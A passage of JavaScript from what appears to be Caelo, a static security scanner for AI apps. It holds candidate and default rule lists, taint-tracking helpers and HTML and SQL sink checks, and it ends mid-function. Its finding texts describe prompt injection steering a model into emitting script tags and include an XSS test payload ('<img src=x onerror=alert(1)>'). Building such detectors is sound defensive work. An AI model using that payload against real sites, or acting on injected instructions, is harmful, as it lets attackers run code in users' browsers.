// Candidate rules, coverage waves 1 and 2 (ops/strategy/caelo-coverage-map-2026-12-08.md, build plan
// items 2 to 10, and privacy items C3 and C6). Status: CANDIDATE. None of these run by default. They run only when the scan
// asks for them (scanDir option `candidates`, or CAELO_CANDIDATE_RULES=1, or a comma list of rule ids),
// so their findings never reach a default report until each one passes the precision gate: 80% or more
// precision, a 95% Wilson lower bound of 60% or more, and at least 10 blind-labelled hits on a corpus no
// fix was made from. Rules that pass move to DEFAULT_RULES; shipped rules that fail move to
// DOWNGRADED_RULES.
//
// Like lib/rules.js, every check is a deterministic match over one file's text (plus, for vector
// search, a join across files). Nothing here runs project code, calls a network service or uses a
// model. Data flow is followed only inside one file, from a model call to a sink, and only while the
// sink is within FLOW_LINES lines of the value it uses; anything longer is out of scope on purpose.
//
// Every finding is an outcome: `why` starts with "Risk: " (what can go wrong, in plain English) and
// `fix` starts with "Fix: " and contains "Prove it: " (the exact fix and how to show it worked).
import { AI_PROVIDERS, AI_CALL_RE, NOT_SERVED_RE, CODE_FILE_RE, lineCounter, longLiterals, TEACHING_PATH_RE, splitTop } from "./rules.js";

// Rules that passed the precision gate on the held-out corpus (ops/reports/caelo-precision-gate-
// 2026-12-08.md: 70% or more, 95% Wilson lower bound 50% or more, at least 10 labelled hits). They run
// in every scan and their findings are ordinary findings, no longer marked candidate.
// Fresh-3 gate (ops/reports/precision-fresh3/score-fresh3.md, 300 unseen repos, blind labels):
// ai-reliability.no-timeout scored 23/40 (57%, Wilson 42% to 71%) and left this list.
// Fresh-5 gate of 10 Dec 2026 (80% and Wilson 60%; ops/reports/precision-fresh5/score-fresh5.md, 300
// unseen repos, blind labels): no-timeout 33/40 (83%; also 35/40 on fresh-4) and no-rate-limit 13/15
// (87%) passed.
export const DEFAULT_RULES = Object.freeze([
  "ai-reliability.no-timeout",
  "ai-spend.no-rate-limit",
]);

// Shipped rules from lib/rules.js that failed the same gate. Not deleted: off by default and selectable
// like any candidate (CAELO_CANDIDATE_RULES), so they stop reaching client reports until fixed.
// The detector fix of 8 Dec 2026 (secrets by file context, public-by-design keys as notes, Supabase
// reachability, env placeholders, prompt cache evidence) brought the other failed rules back on; the
// before and after numbers are in ops/reports/caelo-detector-fix-2026-12-08.md.
// Fresh-3 gate of 9 Dec 2026 downgraded four more default rules (score-fresh3.md): no-usage-cap 10/16
// (63%), permissive-policy 19/40 (48%), public-read-policy 4/11 (36%), no-timeout 23/40 (57%).
// Fresh-5 gate of 10 Dec 2026 downgraded three more (score-fresh5.md): unauthenticated-route 6/12 (50%),
// firebase.open-rule 6/15 (40%), browser.public-secret-name 7/16 (44%).
export const DOWNGRADED_RULES = Object.freeze([
  "ai-spend.no-usage-cap",
  "supabase.permissive-policy",
  "supabase.public-read-policy",
  "ai-spend.unauthenticated-route",
  "firebase.open-rule",
  "browser.public-secret-name",
  // New on 14 Dec 2026 and not yet measured on a blind test, so it starts off like the rules above.
  "browser.next-config-env",
]);

// Low notes that are off by default (detector fix of 8 Dec 2026, after the precision gate): a
// secret-shaped value in tests, fixtures, examples or datasets, and a Google key that is public by
// design (Firebase config, browser Maps). Selectable like a candidate; never part of the score.
export const NOTE_RULES = Object.freeze([
  "secrets.test-data",
  "secrets.public-key",
]);

/** True when a finding comes from a downgraded rule. */
export function isDowngraded(f) {
  return DOWNGRADED_RULES.includes(f.ruleId);
}

export const CANDIDATE_RULES = Object.freeze([
  "ai-output.html",
  "ai-output.sql",
  "ai-output.code-eval",
  "ai-output.shell",
  "ai-prompt.secret-in-prompt",
  "ai-prompt.client-system-prompt",
  "ai-privacy.prompt-logged",
  "ai-privacy.pii-to-provider",
  "ai-agent.unbounded-loop",
  "ai-agent.unconfirmed-action",
  "ai-rag.no-tenant-filter",
  // Wave 2 (coverage map items 4, 7, 9, 10 and privacy C3, C6). ai-reliability.no-timeout passed
  // the gate and moved to DEFAULT_RULES.
  "ai-reliability.unbounded-retry",
  "ai-reliability.stream-unhandled",
  "ai-reliability.unvalidated-json",
  "cors.credentialed-wildcard",
  "cors.reflected-origin",
  "mcp.unrestricted-fs-shell",
  "mcp.http-no-auth",
  "mcp.token-passthrough",
  "ai-privacy.unbounded-retention",
  "ai-privacy.prompt-to-analytics",
  // AI spend leaks held back on 8 Dec 2026 for lack of evidence (lib/rules.js, AI spend section).
  "ai-spend.client-trusted-usage",
  "ai-spend.non-atomic-credit",
  // Price savings candidates of 9 Dec 2026: an OpenAI prompt whose long fixed text is pushed behind
  // per-request data, and a top-tier model used for a short label.
  "ai-spend.prompt-cache-broken-prefix",
  "ai-spend.expensive-model-for-simple-task",
  // Access rules of 10 Dec 2026 (lib/access-rules.js): the two most common serious misses of a hand audit.
  "access.open-api",
  "access.signing-secret-fallback",
  ...DOWNGRADED_RULES,
  ...NOTE_RULES,
]);

/** The candidate rules a scan runs plus every rule that passed the gate. */
export function activeRules(selection) {
  const s = new Set(DEFAULT_RULES);
  if (selection) for (const id of selection) s.add(id);
  return s;
}

/**
 * Which candidate rules a scan should run: null for none (the default), or a Set of rule ids.
 * `option` is the scanDir option (true, an array of ids, or a comma string); without it the
 * CAELO_CANDIDATE_RULES environment variable decides ("1", "all", or a comma list of ids).
 */
export function candidateSelection(option, env = process.env.CAELO_CANDIDATE_RULES) {
  const raw = option === undefined || option === null ? env : option;
  if (raw === undefined || raw === null || raw === false || raw === "" || raw === "0") return null;
  if (raw === true || raw === "1" || raw === "all" || raw === "true") return new Set(CANDIDATE_RULES);
  const ids = (Array.isArray(raw) ? raw : String(raw).split(",")).map((s) => String(s).trim()).filter(Boolean);
  const picked = new Set();
  for (const id of ids) {
    if (id === "all") return new Set(CANDIDATE_RULES);
    // A prefix such as "ai-output" selects every rule in that family.
    for (const r of CANDIDATE_RULES) if (r === id || r.startsWith(id + ".")) picked.add(r);
  }
  return picked.size ? picked : null;
}

// ---- Shared text helpers -------------------------------------------------------------------------
const FLOW_LINES = 80; // a model value reaches a sink only if it was set at most this many lines above
const MAX_LINE = 3000; // minified or generated files are skipped: one line longer than this

function hasLongLine(text) {
  let start = 0;
  for (;;) {
    const end = text.indexOf("\n", start);
    if ((end === -1 ? text.length : end) - start > MAX_LINE) return true;
    if (end === -1) return false;
    start = end + 1;
  }
}

/** Index just past the end of the string or template literal that opens at `i`. */
function skipString(text, i, end) {
  const q = text[i];
  if (q !== "`" && text.startsWith(q + q + q, i)) {
    const k = text.indexOf(q + q + q, i + 3);
    return k === -1 || k > end ? end : k + 2;
  }
  for (let k = i + 1; k < end; k++) {
    const c = text[k];
    if (c === "\\") { k++; continue; }
    if (c === q) return k;
    if (q !== "`" && c === "\n") return k; // an apostrophe in a comment, not a string
    if (q === "`" && c === "$" && text[k + 1] === "{") {
      const close = matchClose(text, k + 1, end - k);
      if (close === -1) return end;
      k = close;
    }
  }
  return end;
}

/** Index of the bracket that closes the one at `open` ( ( [ { ), or -1. Strings and // comments skipped. */
function matchClose(text, open, max = 20000) {
  const want = { "(": ")", "[": "]", "{": "}" };
  const stack = [];
  const end = Math.min(text.length, open + max);
  for (let i = open; i < end; i++) {
    const c = text[i];
    if (c === '"' || c === "'" || c === "`") { i = skipString(text, i, end); continue; }
    if (c === "/" && text[i + 1] === "/" && i > open) {
      const n = text.indexOf("\n", i);
      i = n === -1 ? end : n;
      continue;
    }
    if (c === "(" || c === "[" || c === "{") stack.push(want[c]);
    else if (c === ")" || c === "]" || c === "}") {
      if (stack.pop() !== c) return -1;
      if (!stack.length) return i;
    }
  }
  return -1;
}

/** The text between the bracket at `open` and its match (or a bounded slice when unmatched). */
function inside(text, open, max = 20000) {
  const close = matchClose(text, open, max);
  return close === -1 ? text.slice(open + 1, open + 1 + Math.min(max, 2000)) : text.slice(open + 1, close);
}

/** First argument of a call whose `(` is at `open`: up to the first top-level comma. */
function firstArg(text, open) {
  const body = inside(text, open, 6000);
  let depth = 0;
  for (let i = 0; i < body.length; i++) {
    const c = body[i];
    if (c === '"' || c === "'" || c === "`") { i = skipString(body, i, body.length); continue; }
    if ("([{".includes(c)) depth++;
    else if (")]}".includes(c)) depth--;
    else if (c === "," && depth === 0) return body.slice(0, i);
  }
  return body;
}

/** A Python block: the header line at `index` and every following line indented deeper (or blank). */
function pyBlock(text, index) {
  const lineStart = text.lastIndexOf("\n", index - 1) + 1;
  const indent = /^[ \t]*/.exec(text.slice(lineStart, lineStart + 200))[0].length;
  let pos = text.indexOf("\n", index);
  if (pos === -1) return { body: "", end: text.length };
  const start = pos + 1;
  let lines = 0;
  while (pos !== -1 && pos < text.length && lines++ < 600) {
    const next = text.indexOf("\n", pos + 1);
    const line = text.slice(pos + 1, next === -1 ? text.length : next);
    if (line.trim() && /^[ \t]*/.exec(line)[0].length <= indent) break;
    pos = next;
  }
  const end = pos === -1 ? text.length : pos;
  return { body: text.slice(start, end), end };
}

/** The body of a loop or function whose header is at `index` (brace block, or Python indentation). */
function blockAt(text, index, python) {
  if (python) return pyBlock(text, index);
  const open = text.indexOf("{", index);
  if (open === -1 || open - index > 400) return { body: "", end: index };
  const close = matchClose(text, open, 40000);
  return { body: close === -1 ? text.slice(open + 1, open + 4000) : text.slice(open + 1, close), end: close === -1 ? open + 4000 : close };
}

/** Expressions interpolated into a string span: `${...}` in templates, {...} in Python f-strings. */
function interpolations(span, python) {
  const out = [];
  if (python) {
    for (const m of span.matchAll(/(?<!\{)\{(?!\{)([^{}\n]{1,150})\}/g)) out.push(m[1].replace(/![rsa]$|:[^:]*$/, "").trim());
    return out;
  }
  for (let i = span.indexOf("${"); i !== -1; i = span.indexOf("${", i + 2)) {
    const close = matchClose(span, i + 1, 600);
    if (close === -1) break;
    out.push(span.slice(i + 2, close).trim());
    i = close;
  }
  return out;
}

const escapeRe = (s) => s.replace(/[$]/g, "\\$");
const refCache = new Map();
const nameRef = (name) => {
  let re = refCache.get(name);
  if (!re) { re = new RegExp(`(?<![\\w$.])${escapeRe(name)}(?![\\w$])`); if (refCache.size < 5000) refCache.set(name, re); }
  return re;
};
// String literal contents blanked, so a word inside quotes is not read as a variable.
const stripStrings = (s) => s.replace(/(["'`])(?:\\.|(?!\1)[^\\\n])*\1/g, '""');
/** Strings blanked, but the values put into a template or f-string kept: `out/${name}.mp4` still names name. */
const stripLiterals = (s, python) => {
  const kept = [];
  if (python) {
    for (const m of s.matchAll(/(?<![\w])(?:[rR]?[fF][rR]?)("{3}|'{3}|"|')((?:\\.|(?!\1)[^\\])*)\1/g)) kept.push(...interpolations(m[0], true));
  } else {
    for (const m of s.matchAll(/`(?:\\.|[^\\`])*`/g)) kept.push(...interpolations(m[0], false));
  }
  // A length or a count is a number, not the text.
  const values = kept.filter((k) => !/\.(?:length|size|toFixed\([^)]*\))\s*$|^\s*len\(/.test(k)).map(stripStrings);
  return [stripStrings(s), ...values].join(" ; ");
};

// ---- What kind of file is this -------------------------------------------------------------------
// The file talks to a model: a provider SDK or HTTP endpoint, an AI SDK, LangChain, or a chat hook.
const AI_FILE_RE =
  /from ['"]ai['"]|from ['"]ai\/react['"]|@ai-sdk\/|useChat\(|useCompletion\(|langchain|llama_?index|openrouter\.ai|\bollama\b|groq|mistralai|@mistralai|cohere|replicate|together(?:\.ai|-ai)|litellm|dangerouslyAllowBrowser/;
const isAiFile = (text) => AI_FILE_RE.test(text) || AI_PROVIDERS.some(([, re]) => re.test(text));
const SERVER_MARK_RE =
  /['"]use server['"]|import ['"]server-only['"]|Deno\.serve|from ['"]express['"]|require\(['"]express['"]\)|from ['"](?:hono|fastify|koa)['"]|export (?:async )?function (?:POST|GET|PUT|PATCH|DELETE)\b|export default (?:async )?function handler|createServerFn|httpAction\(|getServerSideProps|from ['"]next\/server['"]|process\.env\.(?!NEXT_PUBLIC_|VITE_|REACT_APP_|EXPO_PUBLIC_|NODE_ENV)\w+/;
const SERVER_PATH_RE =
  /(?:^|\/)(?:api|server|servers|functions|supabase\/functions|netlify|backend|routes|lambda|workers?|actions)\/|\.server\.[cm]?[jt]sx?$|(?:^|\/)\+server\.[jt]s$|(?:^|\/)route\.[cm]?[jt]sx?$|(?:^|\/)middleware\.[jt]s$/;
const CLIENT_MARK_RE =
  /import\.meta\.env\.VITE_|dangerouslyAllowBrowser|useState\(|useEffect\(|useChat\(|\bwindow\.|\bdocument\.|localStorage|<template>|onMount\(/;
const WEB_PY_RE = /from fastapi|import fastapi|from flask|import flask|django|streamlit|gradio|from aiohttp|starlette|uvicorn|lambda_handler|functions_framework|@app\.(?:route|get|post)/;

function isClientFile(rel, text) {
  if (/\.py$/i.test(rel)) return false;
  if (/^\s*(?:\/\/[^\n]*\n\s*)*['"]use client['"]/.test(text)) return true;
  if (SERVER_PATH_RE.test(rel) || SERVER_MARK_RE.test(text)) return false;
  return /\.(?:[jt]sx|vue|svelte)$/i.test(rel) || (/\.[cm]?[jt]s$/i.test(rel) && CLIENT_MARK_RE.test(text));
}
function isServerFile(rel, text) {
  if (/\.py$/i.test(rel)) return WEB_PY_RE.test(text);
  if (isClientFile(rel, text)) return false;
  return SERVER_PATH_RE.test(rel) || SERVER_MARK_RE.test(text);
}

// ---- Model output: where it comes from ----------------------------------------------------------
// A call that returns model text, and the shapes model text is read out of a response.
const MODEL_CALL_RE = new RegExp(
  AI_CALL_RE.source +
    String.raw`|useChat\(|useCompletion\(|useAssistant\(|\b(?:llm|chain|model|agent|chat|executor|qa|rag|crew|graph)\w*\s*\.\s*(?:invoke|ainvoke|predict|apredict|run|arun|kickoff|stream|astream)\(|\bollama\.(?:chat|generate)\(|\.completions\.create\(|\bcompletion\(\s*model\s*=`,
);
const OUTPUT_ACCESS_RE =
  /\.choices\s*\[\s*0\s*\]|\.output_text\b|\.content\s*\[\s*0\s*\]\s*\.text\b|\.response\s*\.\s*text\s*\(\s*\)|\.generated_text\b|\.candidates\s*\[\s*0\s*\]|\.tool_calls\b|\.toolCalls\b|\.function_call\b|\.functionCall\b/;
// A sanitizer or an escaping renderer in an expression stops the flow.
const SANITIZER_RE =
  /DOMPurify|purify|sanitiz|xss\(|filterXSS|escape(?:Html|HTML|_html)?\(|html\.escape|markupsafe\.escape|bleach|\bnh3\b|insane\(|hljs\.highlight|katex\.render|Prism\.highlight|encodeURIComponent|shlex\.quote|shellescape|shell-quote|quote\(|parseInt\(|Number\(|int\(|float\(|JSON\.stringify\(/;
// The names a chat component usually uses for an assistant message, in files that render one.
const CHAT_RENDER_HINT_RE = /['"]assistant['"]|\bisBot\b|\bisAI\b|\bisAssistant\b|(?:sender|author|from|type)\s*={2,3}\s*['"](?:ai|bot|model)['"]/;
// A browser file that asks the app's own AI endpoint and reads the reply out of the JSON it returns.
const AI_ENDPOINT_RE = /(?:\bfetch|\baxios(?:\.post)?|\$\.(?:post|ajax))\(\s*["'`][^"'`\n]{0,120}\/(?:chat|chatbot|ask|ask-ai|completions?|assistant|ai|gpt|llm|generate)(?=["'`/?])/;
const REPLY_FIELD = String.raw`(?:reply|answer|completion|response|output|ai_?(?:reply|response|answer|message)|bot_?(?:reply|response|message)|generated_?\w*)`;
/** Matches `data.reply` for every name that holds that endpoint's JSON, or null when the file has none. */
function replyAccess(text) {
  if (!AI_ENDPOINT_RE.test(text)) return null;
  const roots = new Set();
  for (const m of text.matchAll(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*await\s+[\w$.]+\.json\(\)|\.json\(\)\s*\)\s*\.then\(\s*(?:async\s*)?(?:function\s*)?\(?\s*([A-Za-z_$][\w$]*)/g)) if (roots.size < 20) roots.add(m[1] || m[2]);
  if (!roots.size) return null;
  return new RegExp(String.raw`(?<![\w$.])(?:${[...roots].map(escapeRe).join("|")})\??\.(?:data\??\.)?${REPLY_FIELD}\b(?!\s*\.\s*length)`, "i");
}
// A markdown component whose content is named for what the model said. An FAQ answer is the site's own text.
const ANSWER_CHILD_RE = /<(?:React)?Markdown\b(?:[^<]|<(?!\/)){0,800}?>\s*\{\s*(?:[\w$]+\??\.)*(?:ai|bot|llm|model|chat|assistant)?_?(?:answer|reply|completion)(?:Text)?\s*(?:\|\||\?\?|\})/i;
const CHAT_MESSAGE_EXPR_RE = /\b(?:message|msg|m|item|chat|entry|turn|bubble|response|reply|answer)\s*\.\s*(?:content|text|message|body|html|answer)\b/;

/** Tool handlers: their parameters are chosen by the model, so they count as model output. */
function toolSpans(text, python) {
  const spans = [];
  if (python) {
    if (/FastMCP|from mcp\b|mcp\.server/.test(text)) return spans;
    const re = /^[ \t]*@(?:tool|function_tool|kernel_function|ai_function|llm\.ai_callable|(?:agent|\w+_agent)\.tool(?:_plain)?)\b[^\n]*\n(?:[ \t]*@[^\n]*\n)*([ \t]*)(?:async\s+)?def\s+(\w+)\s*\(([^)]{0,400})\)/gm;
    for (const m of text.matchAll(re)) {
      const defAt = m.index + m[0].lastIndexOf("def ");
      const { body, end } = pyBlock(text, defAt);
      const params = m[3].split(",").map((p) => p.split(/[:=]/)[0].replace(/^\*+/, "").trim()).filter((p) => p && !/^(?:self|cls|ctx|context|run_context|wrapper)$/.test(p));
      spans.push({ name: m[2], index: defAt, end, body, params, kind: "python" });
    }
    return spans;
  }
  if (!/from ['"](?:ai|@openai\/agents|@langchain\/core\/tools|langchain\/tools|@mastra\/core(?:\/tools)?)['"]|DynamicStructuredTool|DynamicTool|createTool\(/.test(text)) return spans;
  const re = /(?:(['"]?)([A-Za-z_$][\w$-]*)\1\s*:\s*)?(?<![\w$.])(?:tool|createTool)\s*\(\s*(?:\{|async\b|\()|new\s+Dynamic(?:Structured)?Tool\s*\(\s*\{/g;
  for (const m of text.matchAll(re)) {
    const callOpen = text.indexOf("(", m.index);
    const whole = inside(text, callOpen, 30000);
    const end = callOpen + 1 + whole.length;
    const named = /\bname\s*:\s*['"]([\w-]+)['"]/.exec(whole) || /\bid\s*:\s*['"]([\w-]+)['"]/.exec(whole);
    const name = (named && named[1]) || m[2] || "tool";
    const handler = /(?:execute|func|handler|run)\s*:\s*(?:async\s+)?(?:\(\s*(\{[^}]{0,300}\}|[^)]{0,200})\)|([A-Za-z_$][\w$]*))\s*=>|(?:async\s+)?(?:execute|func|handler|run)\s*\(\s*(\{[^}]{0,300}\}|[^)]{0,200})\)\s*\{|^\s*async\s*\(\s*(\{[^}]{0,300}\}|[^)]{0,200})\)\s*=>/.exec(whole);
    if (!handler) { spans.push({ name, index: m.index, end, body: whole, params: [], kind: "js", noHandler: true }); continue; }
    const rawParams = handler[1] || handler[2] || handler[3] || handler[4] || "";
    const params = rawParams.replace(/^\{|\}$/g, "").split(",").map((p) => p.split(/[:=]/)[0].replace(/\.\.\./, "").trim()).filter((p) => /^[A-Za-z_$][\w$]*$/.test(p));
    spans.push({ name, index: m.index, end, body: whole.slice(handler.index), params, kind: "js" });
  }
  return spans;
}

const helperCache = new Map();
function sanitizingHelper(text, name) {
  const key = name + ":" + text.length;
  if (helperCache.has(key)) return helperCache.get(key);
  const n = escapeRe(name);
  const def = new RegExp(String.raw`(?:function\s+${n}\s*\(|(?:const|let|var)\s+${n}\s*=\s*(?:async\s*)?\([^)]*\)\s*=>|def\s+${n}\s*\()`).exec(text);
  // Escaping only code blocks is not enough (the rest goes in raw), so only a sanitizer counts, or an
  // escape of the whole input (the parameter, or a name set from it) before the helper adds its own tags.
  const body = def ? text.slice(def.index, def.index + 1500) : "";
  let ok = !!def && /DOMPurify|sanitiz|purify|bleach|nh3/.test(body);
  if (def && !ok) {
    const param = /\(\s*([A-Za-z_$][\w$]*)/.exec(text.slice(def.index + def[0].length - 1, def.index + def[0].length + 200));
    if (param) {
      const names = [param[1]];
      for (const a of body.matchAll(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*([^;\n]{0,200})/g)) if (names.some((x) => nameRef(x).test(a[2]))) names.push(a[1]);
      ok = names.some((x) => new RegExp(String.raw`\b(?:escape(?:_?[Hh]tml|HTML)?|htmlEscape|escHtml)\s*\(\s*${escapeRe(x)}\s*\)`).test(body));
    }
  }
  if (helperCache.size > 2000) helperCache.clear();
  helperCache.set(key, ok);
  return ok;
}

/**
 * Follow model output through assignments inside one file. Returns `tainted(expr, index)`: does this
 * expression, at this position, carry model text (a response field, or a name most recently set from
 * model output at most FLOW_LINES lines above, with no sanitizer in between)?
 */
function modelFlow(text, python, rel) {
  const lineOf = lineCounter(text);
  const events = []; // { index, name, tainted }
  const add = (index, name, tainted) => events.push({ index, name, tainted, line: lineOf(index) });
  const assignRe = python
    ? /^[ \t]*([A-Za-z_]\w*)(?:\s*:\s*[\w\[\], .|]+)?\s*=(?!=)\s*([^\n]{1,400})/gm
    : /\b(?:const|let|var)\s+(?:([A-Za-z_$][\w$]*)|\{([^}]{1,300})\}|\[([^\]]{1,200})\])\s*(?::\s*[^=;\n]{1,80})?=(?!=)\s*([^;\n]{1,400})|^[ \t]*([A-Za-z_$][\w$]*)\s*\+?=(?!=)\s*([^;\n]{1,400})/gm;
  const assigns = [];
  for (const m of text.matchAll(assignRe)) {
    const rhs = python ? m[2] : m[4] ?? m[6];
    const names = python ? [m[1]] : m[1] ? [m[1]] : m[5] ? [m[5]] : (m[2] || m[3] || "").split(",").map((s) => s.split(":").pop().split("=")[0].replace(/\.\.\./, "").trim()).filter((s) => /^[A-Za-z_$][\w$]*$/.test(s));
    assigns.push({ index: m.index, names, rhs });
  }
  // Loop and callback parameters over a model value: messages.map((m) => ...), for m in messages.
  const iterRe = python
    ? /\bfor\s+([A-Za-z_]\w*)\s+in\s+([A-Za-z_][\w.]*)/g
    : /\b([A-Za-z_$][\w$.]*)\s*\.\s*(?:map|forEach|filter|flatMap|find)\(\s*(?:async\s*)?\(?\s*\{?\s*([A-Za-z_$][\w$]*)/g;
  for (const m of text.matchAll(iterRe)) assigns.push({ index: m.index, names: [python ? m[1] : m[2]], rhs: python ? m[2] : m[1], iter: true });
  // Tool parameters are model output inside the handler, and nothing outside it.
  const tools = toolSpans(text, python);
  for (const t of tools) for (const p of t.params.filter((n) => /^[A-Za-z_$][\w$]*$/.test(n))) { assigns.push({ index: t.index, names: [p], rhs: null, model: true }); assigns.push({ index: t.end, names: [p], rhs: null, reset: true }); }
  assigns.sort((a, b) => a.index - b.index);

  const chatUi = /\.(?:[jt]sx|vue|svelte)$/i.test(rel) && CHAT_RENDER_HINT_RE.test(text);
  const replyRe = python ? null : replyAccess(text);
  const live = new Map(); // tainted name -> line it was set on
  const exprTainted = (expr, index) => {
    if (!expr || SANITIZER_RE.test(expr)) return false;
    if (OUTPUT_ACCESS_RE.test(expr) || (chatUi && CHAT_MESSAGE_EXPR_RE.test(expr)) || (replyRe && replyRe.test(expr))) return true;
    const line = lineOf(index);
    for (const [name, at] of live) if (line - at <= FLOW_LINES && nameRef(name).test(expr)) return true;
    return false;
  };
  for (const a of assigns) {
    let t;
    if (a.reset) t = false;
    else if (a.model) t = true;
    else if (SANITIZER_RE.test(a.rhs)) t = false;
    else t = MODEL_CALL_RE.test(a.rhs) || exprTainted(stripLiterals(a.rhs, python), a.index);
    const line = lineOf(a.index);
    for (const n of a.names) {
      if (t) live.set(n, line);
      else live.delete(n);
      add(a.index, n, t);
    }
  }
  // Replay to answer questions about a given position.
  return {
    tools,
    tainted(expr, index) {
      if (!expr || SANITIZER_RE.test(expr)) return false;
      // A helper defined in this file that sanitizes what it returns.
      for (const c of expr.matchAll(/(?<![\w$])([A-Za-z_$][\w$]*)\s*\(/g)) if (sanitizingHelper(text, c[1])) return false;
      if (OUTPUT_ACCESS_RE.test(expr) || (chatUi && CHAT_MESSAGE_EXPR_RE.test(expr)) || (replyRe && replyRe.test(expr))) return true;
      const line = lineOf(index);
      const bare = stripLiterals(expr, python);
      const last = new Map();
      for (const e of events) { if (e.index >= index) break; last.set(e.name, e); }
      for (const [name, e] of last) if (e.tainted && line - e.line <= FLOW_LINES && nameRef(name).test(bare)) return true;
      return false;
    },
  };
}

// ---- Item 2: model output reaching HTML, SQL, eval or a shell ------------------------------------
const HTML_SINKS_JS = [
  [/dangerouslySetInnerHTML\s*=\s*\{\s*\{\s*__html\s*:\s*/g, "dangerouslySetInnerHTML"],
  [/\.(?:innerHTML|outerHTML)\s*\+?=(?!=)\s*/g, "innerHTML"],
  [/\.insertAdjacentHTML\(\s*[^,]{1,40},\s*/g, "insertAdjacentHTML"],
  [/\bv-html\s*=\s*"/g, "v-html"],
  [/\{@html\s+/g, "{@html}"],
  [/\bdocument\.write(?:ln)?\(\s*/g, "document.write"],
  // A server that puts the answer into a page it sends: res.send(`<article>${html}</article>`).
  [/\b(?:res|reply|response)(?:\.status\(\d+\)|\.type\([^)]{0,40}\))*\.(?:send|end|write)\(\s*(?=["'`])/g, "an HTML response"],
  [/\bc\.html\(\s*|\bnew\s+Response\(\s*(?=["'`]\s*<)/g, "an HTML response"],
];
const HTML_SINKS_PY = [
  [/\bst\.(?:markdown|write|html)\(\s*/g, "st.markdown(unsafe_allow_html=True)", /unsafe_allow_html\s*=\s*True/],
  [/\b(?:components\.html|gr\.HTML|Markup|mark_safe|render_template_string|HTMLResponse)\(\s*(?:value\s*=\s*|content\s*=\s*)?/g, "an HTML response"],
];
const SQL_RECEIVER_RE = /^(?:db|conn\w*|con|connection|client|pool|sql|database|knex|prisma|tx|trx|pg|mysql|sqlite\w*|duckdb|sequelize|session|cursor|cur|c|engine|turso|neon|d1|DB|spark|pd)$/i;
const SQL_WORD_RE = /\b(?:SELECT|INSERT|UPDATE|DELETE|WITH|CREATE|DROP|ALTER|FROM|WHERE)\b/i;

function lineSpan(text, index) {
  const end = text.indexOf("\n", index);
  return text.slice(index, end === -1 ? text.length : Math.min(end, index + 400));
}

function scanModelOutput(rel, text, python, flow, sel, add) {
  const ruleOn = (id) => sel.has(id);
  // HTML
  if (ruleOn("ai-output.html")) {
    const sinks = python ? HTML_SINKS_PY : HTML_SINKS_JS;
    for (const [re, label, need] of sinks) {
      re.lastIndex = 0;
      for (const m of text.matchAll(re)) {
        const at = m.index + m[0].length;
        let expr;
        if (python) expr = firstArg(text, text.indexOf("(", m.index));
        else if (label === "v-html") expr = text.slice(at, text.indexOf('"', at));
        else if (label === "{@html}") expr = text.slice(at, text.indexOf("}", at));
        else if (label === "dangerouslySetInnerHTML") expr = inside(text, text.lastIndexOf("{", at), 2000);
        else if (label === "document.write") expr = firstArg(text, text.indexOf("(", m.index));
        else if (label === "an HTML response") {
          expr = firstArg(text, text.lastIndexOf("(", at - 1));
          if (!/<[a-z][a-z0-9]*[\s>]/i.test(expr)) continue;
        }
        else expr = lineSpan(text, at).replace(/;.*$/, "");
        if (need && !need.test(inside(text, text.indexOf("(", m.index), 3000))) continue;
        if (!flow.tainted(expr, m.index)) continue;
        // A helper defined in another file (renderMarkdown(msg.content)): the project pass checks it.
        const call = /^\s*(?:\{\s*)?(?:__html\s*:\s*)?([A-Za-z_$][\w$]*)\s*\(/.exec(expr);
        const helper = call && !new RegExp(String.raw`(?:function\s+${escapeRe(call[1])}\s*\(|(?:const|let|var)\s+${escapeRe(call[1])}\s*=|def\s+${escapeRe(call[1])}\s*\()`).test(text) ? call[1] : undefined;
        add("ai-output.html", m.index, {
          helper,
          title: "Model output is written into the page as raw HTML",
          severity: "high",
          value: `${label} with model text: ${expr.trim().slice(0, 120)}`,
          why: "Risk: the model's answer is inserted as HTML with no sanitizer. Anyone who can steer the model (a user prompt, a web page or document it reads, a poisoned RAG chunk) can make it answer with a <script> or <img onerror> tag, and it runs in your users' browsers with their session: stolen tokens, actions taken as them, or a fake login form.",
          fix: `Fix: render model text as text (let React escape it, or use a markdown renderer with raw HTML off), or pass it through DOMPurify.sanitize() / rehype-sanitize before ${label}. Prove it: add a test that feeds <img src=x onerror=alert(1)> as the model's answer and asserts the rendered output contains no onerror attribute and no <script> tag, then re-run Caelo and this finding is gone.`,
        });
      }
    }
    // react-markdown with raw HTML switched on and no sanitizer, rendering model text.
    if (!python && /rehype-?raw|rehypeRaw/.test(text) && !/rehype-?sanitize|rehypeSanitize|DOMPurify/.test(text)) {
      const m = /rehypePlugins\s*=\s*\{[^}]{0,200}rehypeRaw|rehypeRaw/.exec(text);
      if (m && (isAiFile(text) || CHAT_RENDER_HINT_RE.test(text) || (ANSWER_CHILD_RE.test(text) && !/faq/i.test(rel + text)))) {
        add("ai-output.html", m.index, {
          title: "Model answers are rendered as markdown with raw HTML allowed",
          severity: "high",
          value: "react-markdown with rehype-raw and no rehype-sanitize",
          why: "Risk: rehype-raw lets any HTML in the markdown through, and nothing sanitizes it. A model that has been steered by a prompt, a web page or a document can answer with a script or event handler that runs in your users' browsers as them.",
          fix: "Fix: remove rehype-raw, or add rehype-sanitize after it in rehypePlugins (rehypePlugins={[rehypeRaw, rehypeSanitize]}). Prove it: a test renders the markdown '<img src=x onerror=alert(1)>' through the same component and asserts the output has no onerror attribute; re-run Caelo and this finding is gone.",
        });
      }
    }
  }
  // SQL
  if (ruleOn("ai-output.sql")) {
    const callRe = python
      ? /\b([A-Za-z_]\w*)\s*\.\s*(execute|executemany|executescript|exec_driver_sql|sql|read_sql(?:_query)?)\s*\(|\b(text|read_sql(?:_query)?)\s*\(/g
      : /\b([A-Za-z_$][\w$]*)\s*\.\s*(\$queryRawUnsafe|\$executeRawUnsafe|queryRawUnsafe|executeRawUnsafe|query|execute|exec|raw|unsafe|prepare)\s*\(|\b(sql|Prisma)\s*\.\s*raw\s*\(|\.rpc\(\s*['"](?:exec_sql|execute_sql|run_sql|exec|query|sql|run_query)['"]\s*,/g;
    for (const m of text.matchAll(callRe)) {
      const recv = m[1];
      const unsafeApi = /Unsafe|^raw$|^unsafe$/.test(m[2] || "") || !!m[3];
      if (recv && !unsafeApi && !SQL_RECEIVER_RE.test(recv)) continue;
      if (python && m[3] === "text" && !/sqlalchemy/.test(text)) continue;
